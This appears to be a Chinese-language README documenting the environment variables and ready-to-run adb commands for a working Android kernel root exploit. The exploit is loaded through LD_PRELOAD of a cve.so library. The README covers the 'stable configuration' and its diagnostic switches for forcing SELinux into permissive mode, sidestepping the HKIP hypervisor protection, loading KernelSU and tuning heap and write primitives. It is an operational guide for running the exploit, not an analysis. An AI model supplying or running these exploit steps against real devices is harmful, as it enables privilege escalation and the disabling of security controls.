# 环境变量总表

分两类：
- **复现包脚本的 env**（控制脚本行为）
- **exploit 本体的 env**（控制提权流程，诊断/调参用）

---

## 一、复现包脚本的 env

| 变量 | 作用 | 默认 |
|---|---|---|
| `REPRO_ADB` | adb 可执行文件路径 | `C:\Users\Administrator\adb\adb.exe` 或 PATH 里的 adb |
| `REPRO_ROUNDS` | 最多重启重试轮数 | `3` |
| `REPRO_NO_REBOOT` | `1` = 不重启（只对干净的同 boot 状态有效） | 未设 |
| `REPRO_COOLDOWN` | 每轮之间冷却秒数（设备发热时用 600~900） | `0` |
| `REPRO_ENV` | 整体覆盖 exploit 的环境字符串（调试用） | 稳定配置 |
| `REPRO_SLIDE` | 指定 slide（默认读 `logs/last_slide.txt`） | 读文件 |

用法示例：

```powershell
$env:REPRO_ROUNDS=5; $env:REPRO_COOLDOWN=600; .\01_exploit.ps1
```

```bash
REPRO_ROUNDS=5 REPRO_COOLDOWN=600 bash 01_exploit.sh
```

---

## 二、exploit 本体的 env

稳定配置（`01_exploit` 默认就用这套）：

```
LD_PRELOAD=/data/local/tmp/cve.so
EXP_LOG=1
ROOTSVC=1
SVC_SID=73
SVC_FINAL_INIT=1
SVC_CTX_NAME=off
EXPLOIT_ATTEMPTS=8
SVC_PERM=1
SKIP_CGROUP=1
SKIP_HU=1
NO_KEEPER=1
/system/bin/true
```

### 2.1 稳定路径必须的

| 变量 | 值 | 为什么 |
|---|---|---|
| `LD_PRELOAD` | `/data/local/tmp/cve.so` | 提权本体入口 |
| `EXP_LOG` | `1` | 日志写 `/data/local/tmp/exp.log`（崩溃可取证） |
| `ROOTSVC` | `1` | 走 rootsvc 路径（tsec / gid0 / hvc3 / relay） |
| `SVC_SID` | `73` | 用 init 静态 sid（有效且有全权限）；不传则用扫描到的 shell sid |
| `SVC_FINAL_INIT` | `1` | 保持最终 sid + worker 自任 relay（**不 fork**，绕开 HKIP fork BUG） |
| `SVC_CTX_NAME` | `off` | 不做自定义 context 显示（省一步，更稳） |
| `EXPLOIT_ATTEMPTS` | `8` | 同 boot 内 exp64/CFI 重试次数 |
| `SVC_PERM` | `1` | 启用 hvc3 fake-policydb -> SELinux permissive |
| `SKIP_CGROUP` | `1` | `cgroup_escape_self` 在本机写 cgroup.procs 会 panic，跳过 |
| `SKIP_HU` | `1` | enforcing 下部署 hu 文件必失败（无意义），跳过 |
| `NO_KEEPER` | `1` | 跳过 stability keeper fork（省一次 fork） |

### 2.2 诊断 / 调参用（默认不要开）

| 变量 | 作用 | 风险 |
|---|---|---|
| `SVC_PERM=0` | 只提权，**不做** permissive | 安全；能验证 fk3 是否独立成功 |
| `SVC_PERM_ONLY=1` | 反过来：只做 hvc3 permissive，不跑 fk3 | 安全；用来隔离 hvc3 |
| `PSTORE_DUMP=1` | permissive 后把 `/sys/fs/pstore` 内容 dump 到 `/data/local/tmp/pstore_dump.txt` | 安全（可拿到上一次 panic 的内核栈） |
| `RELAY_PAUSE=1` | hvc3 期间让 relay worker 静止（等 perm_ok） | 诊断并发用 |
| `HKIP_SAFEFORK=1` | relay 的 fork 前先降权到 uid=2000（绕 HKIP fork BUG 的备选方案） | 降权本身会触发一次"清位"HVC，有风险 |
| `HKIP_BITS=1` | 尝试把 `hkip_uid_root_bits` 全置 1 | **写这个地址会崩**（被 EL2 监控），仅保留代码路径 |
| `KSU_LOAD=1` | exploit 内嵌 `system()` 加载 KSU | 会崩（system 的 fork 踩 HKIP）；请用 `03_load_ksu.ps1` |
| `SVC_PI_CLEAN=1` | 清理 dangling `pi_blocked_on` | 需要 slab 写，本机不可用（HARDENED_USERCOPY） |
| `SVC_HVC3=0` | 关闭 hvc3 | 等价 `SVC_PERM=0` |
| `KERNELSNITCH_VERBOSE=1` | KernelSnitch 详细日志 | 只影响日志量 |
| `SKB_CLOSE_LAST_MM=1` | exp64 相关实验开关 | 不建议 |

### 2.3 组合示例

**只验证提权（不开 permissive）**：
```bash
adb shell 'LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 \
  SVC_FINAL_INIT=1 SVC_PERM=0 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 /system/bin/true'
```

**只验证 permissive（不跑 fk3）**：
```bash
adb shell 'LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 SVC_PERM_ONLY=1 /system/bin/true'
```

**带 pstore dump（拿上次 panic 栈）**：
```bash
adb shell 'LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 \
  SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 PSTORE_DUMP=1 /system/bin/true'
adb shell 'head -100 /data/local/tmp/pstore_dump.txt'
```

---

## 三、其他有用开关（程序内部行为）

| 变量 | 作用 |
|---|---|
| `RECLAIM_ABSORB_TARGET` | order-3 页吸收目标（默认 0，越大越激进） |
| `RECLAIM_ABSORB_MAX_PAGES` | absorb 上限页数（默认 8192） |
| `EXP_TREE_TARGET_IMG` / `EXP_TREE_VALUE_IMG` | rb_erase 写原语的 oracle 覆盖（调试任意读） |
